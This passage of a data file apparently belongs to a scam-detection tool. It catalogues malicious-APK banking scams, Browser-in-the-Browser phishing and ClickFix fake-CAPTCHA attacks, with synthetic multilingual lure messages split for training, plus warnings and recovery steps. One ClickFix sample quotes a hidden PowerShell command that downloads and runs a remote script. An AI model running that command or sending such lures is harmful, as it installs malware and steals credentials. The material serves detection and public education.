      { phase: 'delivery_or_pivot', phrase: 'Download the official update APK at hxxps://sbi-kyc-update[.]example/BankUpdate.apk.', cues: ['apk_install', 'lookalike_domain', 'link_click'], intervention: 'NEVER download or install `.apk` files sent via WhatsApp, SMS, or Telegram.', risk: 'critical' },
      { phase: 'credential_capture', phrase: 'Allow SMS, Notification, and Accessibility permissions to auto-verify your KYC.', cues: ['malware_delivery'], intervention: 'Do not grant Accessibility or SMS read permissions to any sideloaded app.', risk: 'critical' },
      { phase: 'extraction', phrase: 'Enter your card number, expiry, CVV, and ATM PIN to complete limit upgrade.', cues: ['credential_harvest', 'otp_request'], intervention: 'If installed, immediately enable Airplane Mode and uninstall the app before entering any details.', risk: 'critical' },
      { phase: 'drain_and_exit', phrase: 'Hidden app forwards OTPs silently while draining accounts and taking instant loans.', cues: ['escalation_chain'], intervention: 'Put the phone in Airplane Mode, call your bank from another phone to freeze accounts, and factory-reset if needed.', risk: 'critical' }
    ],
    repaired_samples: [
      { stage_no: 2, source_type: 'scammer_message', text: 'Dear customer, your SBI Card is blocked. Install this update APK from hxxps://sbi-card-kyc[.]example/SBI_Secure.apk to complete KYC and restore your limit. Do not share OTP with anyone; our executive will guide you after installation.', signals: ['brand_impersonation', 'apk_install', 'link_click', 'urgency'], next: 'App requests SMS and Accessibility permissions to intercept OTPs silently.', interv: 'Banks never send APK files on WhatsApp; update apps only from Google Play or App Store.' },
      { stage_no: 2, source_type: 'scammer_message', text: 'Your electricity bill of Rs. 4,850 is unpaid and RTO e-Challan is pending. Download the official payment app at hxxps://echallan-pay-app[.]example/Challan.apk and clear today to avoid disconnection.', signals: ['apk_install', 'urgency', 'lookalike_domain'], next: 'Installed trojan captures banking PINs and forwards SMS OTPs.', interv: 'Never install APK links for electricity bills or e-challans; check official portals directly.' },
      { stage_no: 3, source_type: 'scammer_message', text: 'SBI Card Secure v2.1 - 4.8 Stars Official Partner. Install from hxxps://play-partner-app[.]example/install.apk. Requires SMS, Accessibility, and Overlay permissions for instant card protection.', signals: ['apk_install', 'malware_delivery', 'brand_impersonation'], next: 'Overlay screen steals netbanking credentials while Accessibility blocks uninstallation.', interv: 'Do not install apps from third-party store pages or grant Accessibility permissions.' }
    ],
    extra_samples: [
      { stage_no: 4, lang: 'en', channel: 'phone_call', source_type: 'scammer_call_script', split: 'train', text: 'Sir, once you open the Kotak Update APK we sent on WhatsApp, tap Allow on Accessibility Service and enter your 16-digit card number and PIN in the form so our server refreshes your Rs. 2,00,000 limit.', signals: ['malware_delivery', 'credential_harvest', 'brand_impersonation'], next: 'Attacker immediately logs into netbanking and transfers out funds using intercepted OTPs.', interv: 'Hang up immediately, enable Airplane Mode, and remove the APK.' },
      { stage_no: 0, lang: 'en', channel: 'whatsapp', source_type: 'user_report', split: 'held_out_synthetic', text: 'I downloaded a bank KYC update APK sent on WhatsApp, granted permissions, and within ten minutes my phone was controlled remotely and Rs. 6,97,000 was debited.', signals: ['apk_install', 'malware_delivery', 'brand_impersonation'], next: 'Attackers may also apply for instant pre-approved loans or hijack WhatsApp.', interv: 'Switch on Airplane Mode, call your bank from another device, and report to 1930.' },
      { stage_no: 2, lang: 'hinglish', channel: 'whatsapp', source_type: 'scammer_message', split: 'train', text: 'Dear user, aapka HDFC credit card reward points Rs. 9,500 aaj expire ho raha hai. Redeem karne ke liye hxxps://hdfc-rewards-app[.]example/Reward.apk install karein aur KYC update karein.', signals: ['brand_impersonation', 'apk_install', 'deadline'], next: 'APK install hote hi SMS OTP forward hone lagta hai.', interv: 'WhatsApp se aayi koi bhi .apk file kabhi install na karein.' },
      { stage_no: 3, lang: 'hinglish', channel: 'sms', source_type: 'scammer_message', split: 'dev', text: 'Aapka RTO e-Challan Rs. 2,000 pending hai. Notice aur payment ke liye hxxps://parivahan-challan[.]example/RTO_Challan.apk download karke SMS permission allow karein.', signals: ['apk_install', 'brand_impersonation', 'malware_delivery'], next: 'Phone ka control aur OTP scammers ke paas chala jayega.', interv: 'E-challan sirf parivahan.gov.in par check karein, SMS APK bilkul mat kholein.' },
      { stage_no: 2, lang: 'hi', channel: 'whatsapp', source_type: 'scammer_message', split: 'train', text: 'प्रिय ग्राहक, केवाईसी अधूरा होने के कारण आपका बैंक कार्ड आज ब्लॉक हो जाएगा। तुरंत लिंक hxxps://bank-kyc-apk[.]example/update.apk से ऐप इंस्टॉल करें और विवरण सत्यापित करें।', signals: ['brand_impersonation', 'apk_install', 'deadline'], next: 'फर्जी ऐप एसएमएस और एक्सेसिबिलिटी अनुमति लेकर ओटीपी चुरा लेगा।', interv: 'व्हाट्सएप या एसएमएस से प्राप्त कोई भी एपीके फाइल इंस्टॉल न करें।' },
      { stage_no: 4, lang: 'hi', channel: 'phone_call', source_type: 'scammer_call_script', split: 'held_out_synthetic', text: 'सर, आपने जो चालान एपीके डाउनलोड किया है उसमें एक्सेसिबिलिटी और एसएमएस परमिशन ऑन कीजिए और अपना यूपीआई पिन डालकर सत्यापन पूरा कीजिए।', signals: ['malware_delivery', 'credential_harvest', 'otp_request'], next: 'अनुमति मिलते ही बिना बताए खाते से लाखों रुपये निकल जाएंगे।', interv: 'तुरंत फोन को एयरप्लेन मोड में डालें, ऐप हटाएं और बैंक को सूचित करें।' },
      { stage_no: 0, lang: 'hi', channel: 'whatsapp', source_type: 'user_report', split: 'train', text: 'व्हाट्सएप पर आए बैंक अपडेट एपीके को इंस्टॉल करने के बाद मेरा फोन हैंग होने लगा और बिना किसी ओटीपी के मेरे खाते से Rs. 75,000 कट गए।', signals: ['apk_install', 'malware_delivery', 'brand_impersonation'], next: 'फोन में मैलवेयर अभी भी सक्रिय हो सकता है।', interv: 'फोन को फ्लाइट मोड पर रखकर ऐप अनइंस्टॉल या रीसेट करें और 1930 पर कॉल करें।' },
      { stage_no: 1, lang: 'en', channel: 'sms', source_type: 'scammer_message', split: 'train', text: 'URGENT: Your Kotak Credit Card limit of Rs. 2,50,000 is suspended due to pending e-KYC. Tap hxxps://kotak-card-alert[.]example/kyc today to avoid permanent card deactivation.', signals: ['brand_impersonation', 'urgency', 'link_click'], next: 'Link pushes a sideloaded .apk file claiming to update card KYC.', interv: 'Ignore SMS card-suspension threats; verify inside your official Kotak mobile app.' },
      { stage_no: 5, lang: 'en', channel: 'browser_popup', source_type: 'scammer_message', split: 'train', text: 'System Optimization Complete: Bank verification sync is running in background. Please keep your phone idle for 30 minutes and do not restart.', signals: ['malware_delivery', 'escalation_chain'], next: 'Malware drains bank accounts and intercepts OTPs silently while hiding its icon.', interv: 'Switch on Airplane Mode immediately, remove unknown apps, and call your bank from another phone.' }
    ],
    warning: {
      en: 'This closely matches a Fake App-Store / Malicious APK Scam pattern. Snoopy highlights pattern risk rather than certainty, but real banks, utilities, and RTO offices never distribute `.apk` files over WhatsApp or SMS. Never install sideloaded APKs or grant Accessibility permissions.',
      hinglish: 'Yeh message Fake Banking / Malicious APK pattern se milta-julta lag raha hai. Asli bank, bijli vibhag ya RTO kabhi WhatsApp ya SMS se .apk file nahi bhejta. Anjaan APK install na karein aur SMS/Accessibility permission bilkul mat dein.',
      hi: 'यह संदेश नकली बैंकिंग ऐप या खतरनाक एपीके मैलवेयर घोटाले के पैटर्न जैसा है। कोई भी असली बैंक या सरकारी विभाग व्हाट्सएप या एसएमएस पर .apk फाइल नहीं भेजता। कृपया ऐसी कोई फाइल इंस्टॉल न करें।'
    },
    preventive_actions: [
      'Install banking and utility apps strictly from Google Play Store or Apple App Store.',
      'Disable "Install unknown apps" for WhatsApp, SMS, and browsers on Android.',
      'Never grant Accessibility, Device Admin, or SMS-read permissions to unverified apps.'
    ],
    recovery: [
      'Immediately switch the phone to Airplane Mode, uninstall the malicious APK (or factory-reset if blocked), and call your bank from a clean phone.',
      'Change net-banking, email, and UPI PINs from another device.'
    ],
    reporting: [
      'Call National Cyber Crime Helpline 1930 and file at cybercrime.gov.in.',
      'Forward suspicious APK links/numbers to Sanchar Saathi Chakshu.'
    ],
    extra_cross_refs: [
      { scam_id: 2, relation: 'shared_channel_mechanism' },
      { scam_id: 11, relation: 'shared_channel_mechanism' },
      { scam_id: 49, relation: 'shared_pretext' },
      { scam_id: 63, relation: 'impersonation_sibling' },
      { scam_id: 67, relation: 'escalation_neighbor' }
    ],
    likely_next: [38, 69, 71],
    extra_sources: []
  },

  32: {
    aliases: ['BitB Fake Google/Microsoft Popup', 'HTML Spoofed OAuth Window Phishing', 'DocuSign Browser-in-Browser Phishing', 'ब्राउज़र-इन-द-ब्राउज़र (BitB) फिशिंग'],
    category: 'phishing_bitb',
    taxonomy: { domain: 'malware_remote', vector: 'web_phishing', fraud_type: 'browser_in_the_browser_oauth_phishing', impersonated_entity_type: 'employer' },
    risk_level: 'high',
    severity: { financial_impact: 'high', identity_risk: 'critical', urgency_pressure: 'medium', target_vulnerability: ['office_workers', 'google_microsoft_users', 'executives'] },
    profile: {
      what_it_is: 'Attackers send DocuSign, Adobe, or shared-contract links that render a fake "Sign in with Google/Microsoft" popup drawn entirely with HTML/CSS inside the web page. Even though the fake popup shows a padlock and spoofed address bar, any password and MFA code typed inside is relayed to hijack email, Drive, and linked accounts.',
      summary: 'Phishing pages draw fake HTML browser popups displaying spoofed Google/Microsoft URL bars to steal passwords and real-time MFA tokens.',
      boundaries: {
        includes: ['Fake HTML/CSS login popups mimicking Google, Microsoft, or Apple SSO inside a web tab', 'DocuSign/Adobe/contract lures leading to fake OAuth popups'],
        excludes: ['Windows Win+R PowerShell fake CAPTCHA prompts (#33)', 'DNS/router hijacking on real typed domains (#36)', 'Email invoice bank-account swaps without BitB popup (#35)'],
        closest_confusable_scam_ids: [35, 36, 44, 47]
      },
      how_it_unfolds: 'An urgent email or Slack/WhatsApp message invites the user to sign a DocuSign or contract file. Clicking "Sign in with Google/Microsoft" opens a simulated popup window trapped inside the browser tab with a realistic padlock and URL bar; entering credentials and OTP lets attackers relay the session cookie and take over the mailbox.',
      updated_variants: ['DocuSign and Adobe PDF cloud-share BitB campaigns', 'Reverse-proxy AitM kits capturing MFA session cookies in real time', 'Dark-mode OS-matched BitB popups on mobile and desktop'],
      how_it_was_exposed: 'Documented by security researcher mrd0x, Kaspersky technical analysis, Barracuda Threat Spotlight (DocuSign/Adobe/Microsoft BitB chains), and The Register.',
      actor_profile: 'Credential-harvesting and Adversary-in-the-Middle (AitM) phishing campaigns.',
      typical_targets: ['corporate_employees', 'freelancers', 'cloud_storage_users'],
      typical_channels: ['email', 'whatsapp', 'browser_popup', 'fake_website'],
      scammer_goal: 'OAuth/SSO credential and MFA session-cookie capture',
      what_they_steal: ['google_microsoft_passwords', 'mfa_session_cookies', 'cloud_documents'],
      artifacts_requested: ['sso_password', 'mfa_otp', 'oauth_consent']
    },
    tactic_tags: ['credential_harvest', 'lookalike_domain', 'brand_impersonation', 'link_click', 'otp_request', 'urgency', 'fake_document', 'session_hijack'],
    psychological_triggers: ['routine_sso_habit', 'visual_url_trust', 'work_urgency'],
    keywords_hinglish: ['sign in with google popup', 'docusign link se login', 'fake address bar padlock', 'password manager autofill nahi hua', 'gmail drive hack ho gaya'],
    keywords_hi: ['नकली गूगल लॉगिन पॉपअप', 'डॉक्यूसाइन साझा फाइल फिशिंग', 'ब्राउज़र के अंदर नकली विंडो', 'ताला और यूआरएल बार की नकल', 'पासवर्ड और ओटीपी चोरी'],
    weighted_keywords: [
      { term: 'sign in with google', lang: 'en', weight: 0.84 },
      { term: 'docusign', lang: 'en', weight: 0.80 },
      { term: 'popup login', lang: 'en', weight: 0.86 },
      { term: 'fake google login popup', lang: 'hinglish', weight: 0.90 },
      { term: 'shared document login link', lang: 'hinglish', weight: 0.86 },
      { term: 'साझा दस्तावेज देखने के लिए साइन इन', lang: 'hi', weight: 0.88 },
      { term: 'नकली गूगल लॉगिन पॉपअप विंडो', lang: 'hi', weight: 0.92 }
    ],
    benign_lookalikes: [
      'A genuine OS-level browser popup window that can be dragged outside the parent browser tab, triggers your native password manager autofill, and sits on a real verified domain.'
    ],
    hi_user_reports: [
      'मैंने एक डॉक्यूमेंट शेयरिंग लिंक पर गूगल से साइन इन करने के लिए क्लिक किया, एक पॉपअप खुला जिसमें असली जैसा लॉगिन पता और लॉक आइकन दिख रहा था।',
      'पासवर्ड डालने के अगले ही दिन किसी और जगह से मेरा जीमेल और गूगल ड्राइव एक्सेस हो गया।'
    ],
    stage_extras: [
      { phase: 'lure', phrase: 'You have received a secure DocuSign contract—sign in to view before 5 PM.', cues: ['fake_document', 'urgency'], intervention: 'Verify unexpected DocuSign/file-share links with the sender via a known channel.', risk: 'medium' },
      { phase: 'delivery_or_pivot', phrase: 'Opening hxxps://docu-share-verify[.]example/view — click "Sign in with Google" to unlock.', cues: ['lookalike_domain', 'link_click'], intervention: 'Check the parent page domain carefully before clicking any SSO button.', risk: 'high' },
      { phase: 'credential_capture', phrase: 'Sign in with Google (Simulated popup window trapped inside the tab).', cues: ['brand_impersonation', 'credential_harvest'], intervention: 'Test if the popup can be dragged outside the tab and notice if your password manager stays blank.', risk: 'critical' },
      { phase: 'exploitation', phrase: 'Enter your password and 6-digit authenticator code to complete document access.', cues: ['otp_request', 'session_hijack'], intervention: 'Close the tab immediately if password autofill fails or MFA feels unexpected.', risk: 'critical' },
      { phase: 'drain_and_exit', phrase: 'Mailbox rules added; attacker sends phishing links to all contacts from compromised Drive/Email.', cues: ['escalation_chain'], intervention: 'Revoke all active sessions, change passwords, inspect forwarding rules, and enable passkeys/FIDO2.', risk: 'critical' }
    ],
    repaired_samples: [
      { stage_no: 1, source_type: 'scammer_message', text: 'You have received a secure contract via DocuSign. Sign in with your Microsoft account at hxxps://docusign-contract-view[.]example/doc to review and sign. This link expires in 24 hours.', signals: ['fake_document', 'lookalike_domain', 'link_click', 'deadline'], next: 'Landing page displays a fake HTML popup mimicking Microsoft login.', interv: 'Log into DocuSign directly from your bookmark rather than clicking emailed links.' },
      { stage_no: 3, source_type: 'scammer_message', text: 'Sign in to continue to SecureDocs | Google Account Verification — hxxps://accounts-google-oauth[.]example/signin. Enter your email or phone and password to authorize document access before session timeout.', signals: ['brand_impersonation', 'credential_harvest', 'lookalike_domain'], next: 'Entered password and MFA code are relayed in real time to hijack the Google session.', interv: 'Try dragging the popup beyond the tab edge and verify the real domain; never type credentials if autofill fails.' },
      { stage_no: 1, source_type: 'scammer_message', text: 'Please review the attached client agreement before tonight. Open hxxps://client-drive-share[.]example/contract and click Sign in with Google to view it—the client is waiting urgently.', signals: ['link_click', 'urgency', 'fake_document'], next: 'Fake Google SSO popup harvests email password and OTP.', interv: 'Confirm with your colleague on a separate call before signing into shared links.' }
    ],
    extra_samples: [
      { stage_no: 4, lang: 'en', channel: 'browser_popup', source_type: 'scammer_message', split: 'train', text: 'Two-Step Verification: Confirm your identity by entering the 6-digit code from your authenticator app or SMS (OTP: 482910) to unlock the encrypted PDF.', signals: ['otp_request', 'session_hijack', 'credential_harvest'], next: 'Attacker completes MFA login and gains full Gmail/Drive access.', interv: 'Close the browser tab immediately and verify account security activity.' },
      { stage_no: 0, lang: 'en', channel: 'browser_popup', source_type: 'user_report', split: 'held_out_synthetic', text: 'I clicked Sign in with Google on a shared-file link; the popup looked identical to a real browser window with a padlock, so I entered my password and lost access to my Gmail.', signals: ['brand_impersonation', 'credential_harvest', 'session_hijack'], next: 'Attacker accesses Drive files and messages contacts.', interv: 'Reset your password, sign out of all sessions, and check email forwarding rules.' },
      { stage_no: 2, lang: 'hinglish', channel: 'whatsapp', source_type: 'scammer_message', split: 'train', text: 'Sir client ne urgent agreement bheja hai, aaj shaam se pehle check karna hai. Link hxxps://docs-sign-view[.]example/file khol ke Sign in with Google kar lijiye.', signals: ['link_click', 'urgency', 'fake_document'], next: 'Page ke andar nakli Google login window khul ke password aur OTP chura legi.', interv: 'Anjaan link par khulne wale Google/Microsoft login popup mein password mat daalein.' },
      { stage_no: 3, lang: 'hinglish', channel: 'browser_popup', source_type: 'scammer_message', split: 'dev', text: 'Google Account Sign-In Required: Document dekhne ke liye hxxps://oauth-signin-popup[.]example/login par apna Gmail aur password dobara daalein, session expire ho raha hai.', signals: ['brand_impersonation', 'credential_harvest', 'lookalike_domain'], next: 'Password daalte hi real-time mein aapka account hack ho jayega.', interv: 'Agar browser password manager autofill na kare ya window tab se bahar drag na ho toh turant band karein.' },
      { stage_no: 1, lang: 'hi', channel: 'email', source_type: 'scammer_message', split: 'train', text: 'आपको डॉक्यूसाइन के माध्यम से एक महत्वपूर्ण अनुबंध प्राप्त हुआ है। दस्तावेज देखने के लिए 24 घंटे के भीतर लिंक hxxps://docusign-secure-view[.]example/open पर माइक्रोसॉफ्ट खाते से साइन इन करें।', signals: ['fake_document', 'link_click', 'deadline'], next: 'लिंक पर नकली लॉगिन पॉपअप खुलेगा जो पासवर्ड और ओटीपी चुरा लेगा।', interv: 'संदिग्ध ईमेल लिंक से कभी भी गूगल या माइक्रोसॉफ्ट लॉगिन न करें।' },
      { stage_no: 3, lang: 'hi', channel: 'browser_popup', source_type: 'scammer_message', split: 'held_out_synthetic', text: 'गूगल खाते से जारी रखें: सुरक्षित फाइल खोलने के लिए अपनी ईमेल आईडी, पासवर्ड और सत्यापन कोड दर्ज करें। यह सत्र 10 मिनट में समाप्त हो जाएगा।', signals: ['brand_impersonation', 'credential_harvest', 'otp_request'], next: 'जानकारी डालते ही हैकर आपके जीमेल और ड्राइव पर कब्जा कर लेगा।', interv: 'नकली पॉपअप तुरंत बंद करें; ब्राउज़र टैब के बाहर न खिंचने वाली लॉगिन विंडो से सावधान रहें।' },
      { stage_no: 0, lang: 'hi', channel: 'browser_popup', source_type: 'user_report', split: 'train', text: 'साझा फाइल लिंक पर क्लिक करने से एक नकली गूगल लॉगिन पॉपअप खुला जिसमें लॉक आइकन भी दिख रहा था। पासवर्ड डालने के अगले दिन मेरा जीमेल और ड्राइव हैक हो गया।', signals: ['brand_impersonation', 'credential_harvest', 'session_hijack'], next: 'संपर्कों को फिशिंग लिंक भेजे जा सकते हैं।', interv: 'तुरंत पासवर्ड बदलें, सभी डिवाइस से लॉगआउट करें और पासकी या हार्डवेयर सुरक्षा सक्षम करें।' },
      { stage_no: 5, lang: 'en', channel: 'email', source_type: 'scammer_message', split: 'train', text: 'Hi, please review this urgent vendor invoice I shared on Google Drive at hxxps://drive-share-clone[.]example/inv and click Sign in with Google immediately.', signals: ['session_hijack', 'escalation_chain', 'link_click'], next: 'Compromised mailbox spreads BitB phishing links to all contacts.', interv: 'Verify with the sender by phone, reset passwords, and inspect email forwarding rules.' }
    ],
    warning: {
      en: 'This closely matches a Browser-in-the-Browser (BitB) Phishing pattern. Snoopy highlights pattern risk rather than certainty, but fake HTML login popups can spoof the Google/Microsoft URL bar and padlock. Always check if your password manager autofills and whether the window is a real browser window.',
      hinglish: 'Yeh message ya popup Browser-in-the-Browser (BitB) Phishing pattern se milta-julta lag raha hai. Nakli HTML popup mein Google/Microsoft ka address bar aur lock icon bhi fake ho sakta hai. Password manager autofill aur asli domain zaroor check karein.',
      hi: 'यह संदेश या पॉपअप ब्राउज़र-इन-द-ब्राउज़र (BitB) फिशिंग पैटर्न जैसा प्रतीत होता है। नकली पॉपअप में गूगल या माइक्रोसॉफ्ट का लॉक आइकन और पता भी नकली दिखाया जा सकता है। कृपया अनजान लिंक के लॉगिन पॉपअप में पासवर्ड न डालें।'
    },
    preventive_actions: [
      'Use a password manager or FIDO2 passkeys—both fail to autofill on spoofed BitB domains/popups.',
      'Drag any SSO popup window; a BitB HTML popup cannot leave the browser tab viewport.',
      'Open Google Drive, DocuSign, or Microsoft 365 from your own bookmarks rather than email links.'
    ],
    recovery: [
      'Change your Google/Microsoft password immediately and sign out of all active sessions.',
      'Check mailbox forwarding rules, connected OAuth apps, and recent security alerts.'
    ],
    reporting: [
      'Report the phishing page via your browser/email provider and at cybercrime.gov.in (or 1930 if financial loss occurred).',
      'Alert your workplace IT/security team immediately if it was a corporate account.'
    ],
    extra_cross_refs: [
      { scam_id: 44, relation: 'shared_channel_mechanism' },
      { scam_id: 47, relation: 'shared_pretext' },
      { scam_id: 69, relation: 'escalation_neighbor' }
    ],
    likely_next: [35, 38, 69],
    extra_sources: []
  },

  33: {
    aliases: ['ClickFix Win+R PowerShell Scam', 'Fake Cloudflare Turnstile Malware', 'Copy-Paste Terminal Captcha Trap', 'नकली कैप्चा / क्लिकफिक्स मैलवेयर स्कैम'],
    category: 'malware_clickfix',
    taxonomy: { domain: 'malware_remote', vector: 'web_phishing', fraud_type: 'fake_captcha_clipboard_command_execution', impersonated_entity_type: 'none' },
    risk_level: 'critical',
    severity: { financial_impact: 'critical', identity_risk: 'critical', urgency_pressure: 'medium', target_vulnerability: ['desktop_users', 'crypto_wallet_holders', 'developers'] },
    profile: {
      what_it_is: 'Malicious web pages show a fake Cloudflare Turnstile CAPTCHA, missing video codec prompt, or browser error instructing the user to press Win+R, Ctrl+V, and Enter (or paste a script into Terminal). The site silently copies an obfuscated PowerShell/shell command to the clipboard that installs infostealers like Vidar/Lumma, malicious browser extensions, or RATs.',
      summary: 'Fake CAPTCHA and browser-fix pages trick users into pressing Win+R, Ctrl+V, and Enter to execute clipboard-injected PowerShell infostealer malware.',
      boundaries: {
        includes: ['Fake CAPTCHA / "I am not a robot" prompts instructing Win+R + Ctrl+V + Enter', 'Fake browser error or codec-update popups asking users to paste commands into PowerShell/Terminal'],
        excludes: ['Fake HTML OAuth login popups without command execution (#32)', 'Android sideloaded banking APKs (#31)', 'Generic cracked-software downloads (#66)'],
        closest_confusable_scam_ids: [31, 32, 62, 66, 69]
      },
      how_it_unfolds: 'Landing on a compromised site or crypto search result, the visitor sees a realistic verification widget asking them to run a 3-step keyboard check while secretly writing a PowerShell payload to the clipboard. Running it installs an infostealer/extension that harvests browser cookies, passwords, and crypto wallets.',
      updated_variants: ['Fake Cloudflare Turnstile "Verify you are human" dialogs', 'ClickFix targeting crypto/Web3 users and AI coding tools', 'macOS Terminal copy-paste infostealer lures'],
      how_it_was_exposed: 'Documented in Microsoft Security Blog (Dec 2026 ClickFix crypto campaign), CrowdStrike (563% surge in fake-CAPTCHA ClickFix lures), CSA Singapore Alert AL-2025-068, and Australian Cyber Security Centre Vidar Stealer advisory.',
      actor_profile: 'Infostealer-as-a-Service affiliates deploying compromised WordPress sites and ClickFix templates.',
      typical_targets: ['windows_and_mac_users', 'crypto_investors', 'web_browsers'],
      typical_channels: ['fake_website', 'browser_popup', 'email'],
      scammer_goal: 'User-initiated PowerShell/Terminal malware execution to steal credentials and crypto wallets',
      what_they_steal: ['browser_cookies_and_passwords', 'crypto_wallets', 'session_tokens'],
      artifacts_requested: ['win_r_ctrl_v_execution', 'terminal_command_paste']
    },
    tactic_tags: ['malware_delivery', 'link_click', 'brand_impersonation', 'credential_harvest', 'session_hijack', 'urgency', 'fake_document'],
    psychological_triggers: ['verification_compliance', 'technical_trust', 'routine_captcha_habit'],
    keywords_hinglish: ['verify human win+r ctrl+v', 'powershell window khul ke band', 'captcha ke naam pe command paste', 'browser update terminal fix', 'crypto wallet khali'],
    keywords_hi: ['नकली कैप्चा क्लिकफिक्स स्कैम', 'विन प्लस आर और पेस्ट कमांड', 'पावरशेल विंडो खुलकर बंद होना', 'ब्राउजर एरर फिक्स कमांड', 'क्रिप्टो वॉलेट और पासवर्ड चोरी'],
    weighted_keywords: [
      { term: 'press win+r', lang: 'en', weight: 0.96 },
      { term: 'ctrl+v', lang: 'en', weight: 0.90 },
      { term: 'paste this command', lang: 'en', weight: 0.94 },
      { term: 'captcha ke naam pe command paste', lang: 'hinglish', weight: 0.94 },
      { term: 'win+r dabane bol raha hai', lang: 'hinglish', weight: 0.96 },
      { term: 'विन+आर दबाकर कमांड पेस्ट करें', lang: 'hi', weight: 0.96 },
      { term: 'नकली कैप्चा सत्यापन कमांड', lang: 'hi', weight: 0.94 }
    ],
    benign_lookalikes: [
      'Legitimate Cloudflare or reCAPTCHA checks that only ask you to click a checkbox or identify traffic-light images inside the browser—never opening Windows Run (Win+R), PowerShell, or Terminal.'
    ],
    hi_user_reports: [
      'एक वेबसाइट ने रोबोट नहीं होने की जांच के नाम पर मुझे Win+R, फिर Ctrl+V और Enter दबाने को कहा। एक पावरशेल विंडो खुलकर तुरंत बंद हो गई।',
      'कुछ समय बाद मेरे ब्राउज़र में एक नया एक्सटेंशन जुड़ गया और मेरा क्रिप्टो वॉलेट तथा सेव किए हुए पासवर्ड चोरी हो गए।'
    ],
    stage_extras: [
      { phase: 'lure', phrase: 'Security Check: Verify you are human to continue to the download / crypto dashboard.', cues: ['brand_impersonation', 'link_click'], intervention: 'Real human-verification widgets never require desktop keyboard shortcuts.', risk: 'medium' },
      { phase: 'delivery_or_pivot', phrase: 'Step 1: Press Win+R | Step 2: Press Ctrl+V | Step 3: Press Enter (Clipboard armed silently).', cues: ['malware_delivery'], intervention: 'STOP immediately if any website tells you to press Win+R, open Run, or paste into Terminal.', risk: 'critical' },
      { phase: 'exploitation', phrase: 'PowerShell flashes and silently downloads an infostealer / malicious browser extension.', cues: ['malware_delivery', 'session_hijack'], intervention: 'If executed, disconnect from the internet right away and run a full offline antivirus scan.', risk: 'critical' },
      { phase: 'persistence', phrase: 'Scheduled task and hidden Chrome extension keep stealing cookies across restarts.', cues: ['escalation_chain'], intervention: 'Inspect installed browser extensions, Startup tasks, and Task Scheduler.', risk: 'critical' },
      { phase: 'exfiltration', phrase: 'Saved passwords, Gmail/social cookies, and crypto wallet seeds exfiltrated.', cues: ['credential_harvest'], intervention: 'Rotate all passwords and revoke sessions from a separate clean device; move remaining crypto immediately.', risk: 'critical' }
    ],
    repaired_samples: [
      { stage_no: 2, source_type: 'scammer_message', text: 'Human Verification required on hxxps://cloudflare-check-portal[.]example/verify. To confirm you are not a robot: 1) Press Win+R 2) Press Ctrl+V 3) Press Enter. Do not close this page; verification completes automatically.', signals: ['malware_delivery', 'brand_impersonation', 'link_click'], next: 'Clipboard-injected PowerShell payload installs an infostealer.', interv: 'Close the page immediately; no real CAPTCHA ever asks for Win+R or Ctrl+V.' },
      { stage_no: 2, source_type: 'scammer_message', text: 'Your browser is out of date. Copy this security fix from hxxps://browser-patch-fix[.]example/update and run it in Terminal: powershell -w hidden -c iwr hxxps://patch-cdn[.]example/run.ps1 | iex. Required to play the video.', signals: ['malware_delivery', 'lookalike_domain', 'urgency'], next: 'Running the pasted command downloads a remote-access trojan or stealer.', interv: 'Update browsers only through their built-in settings menu, never via copied Terminal commands.' },
      { stage_no: 2, source_type: 'scammer_message', text: 'The video will not play because the media codec is missing. Run the quick repair from hxxps://codec-fix-helper[.]example/cmd and paste the verification line into PowerShell—it takes 10 seconds.', signals: ['malware_delivery', 'link_click'], next: 'Stealer harvests browser cookies, saved logins, and crypto extensions.', interv: 'Do not run any pasted PowerShell commands; close the site and clear clipboard.' }
    ],
    extra_samples: [
      { stage_no: 1, lang: 'en', channel: 'fake_website', source_type: 'scammer_message', split: 'train', text: 'Cloudflare Security Verification — Checking if the site connection is secure before redirecting to hxxps://crypto-airdrop-claim[.]example/dash. Click Verify Human to copy your session token.', signals: ['brand_impersonation', 'link_click'], next: 'Clicking Verify writes a malicious PowerShell command to the clipboard and shows Win+R steps.', interv: 'Never click suspicious "copy verification token" prompts on unfamiliar sites.' },
      { stage_no: 0, lang: 'en', channel: 'fake_website', source_type: 'user_report', split: 'held_out_synthetic', text: 'A fake CAPTCHA page instructed me to press Win+R, Ctrl+V, and Enter. A PowerShell window flashed briefly, and later an unknown browser extension emptied my wallet.', signals: ['malware_delivery', 'credential_harvest', 'session_hijack'], next: 'Stolen cookies allow attackers to hijack email and social accounts.', interv: 'Disconnect network, scan/reinstall OS, and reset every saved password from a clean device.' },
      { stage_no: 2, lang: 'hinglish', channel: 'fake_website', source_type: 'scammer_message', split: 'train', text: 'Verify you are human: hxxps://human-check-fix[.]example/step par verification poori karne ke liye 1) Win+R dabayein 2) Ctrl+V karein 3) Enter press karein, page auto-unlock ho jayega.', signals: ['malware_delivery', 'link_click'], next: 'PowerShell command run hote hi browser ke passwords aur cookies chori ho jayenge.', interv: 'Kisi bhi website ke kehne par Win+R ya Terminal mein command bilkul paste na karein.' },
      { stage_no: 2, lang: 'hinglish', channel: 'browser_popup', source_type: 'scammer_message', split: 'dev', text: 'Browser error detected! Video chalane ke liye hxxps://update-chrome-fix[.]example/cmd wala command copy karke PowerShell mein run karein, sirf 10 second lagenge.', signals: ['malware_delivery', 'urgency'], next: 'System mein infostealer ya RAT install ho jayega.', interv: 'Browser error ke naam par koi bhi command PowerShell mein run mat kijiye.' },
      { stage_no: 2, lang: 'hi', channel: 'fake_website', source_type: 'scammer_message', split: 'train', text: 'मानव सत्यापन आवश्यक है: hxxps://verify-human-gate[.]example/check पर आगे बढ़ने के लिए 1) Win+R दबाएं 2) Ctrl+V दबाएं 3) Enter दबाएं। यह प्रक्रिया अपने आप पूरी हो जाएगी।', signals: ['malware_delivery', 'link_click'], next: 'क्लिपबोर्ड में छिपा पावरशेल कमांड चलकर सिस्टम से पासवर्ड और कुकीज चुरा लेगा।', interv: 'कोई भी असली कैप्चा Win+R या कमांड पेस्ट करने को नहीं कहता; पेज तुरंत बंद करें।' },
      { stage_no: 2, lang: 'hi', channel: 'browser_popup', source_type: 'scammer_message', split: 'held_out_synthetic', text: 'आपका ब्राउज़र पुराना हो गया है। सुरक्षा अपडेट के लिए लिंक hxxps://fix-browser-now[.]example/patch से कमांड कॉपी करें और टर्मिनल में चलाएं।', signals: ['malware_delivery', 'urgency'], next: 'कमांड चलाने पर कंप्यूटर में जासूसी मैलवेयर इंस्टॉल हो जाएगा।', interv: 'किसी भी पॉपअप या वेबसाइट से कॉपी किया गया कमांड टर्मिनल या पावरशेल में न चलाएं।' },
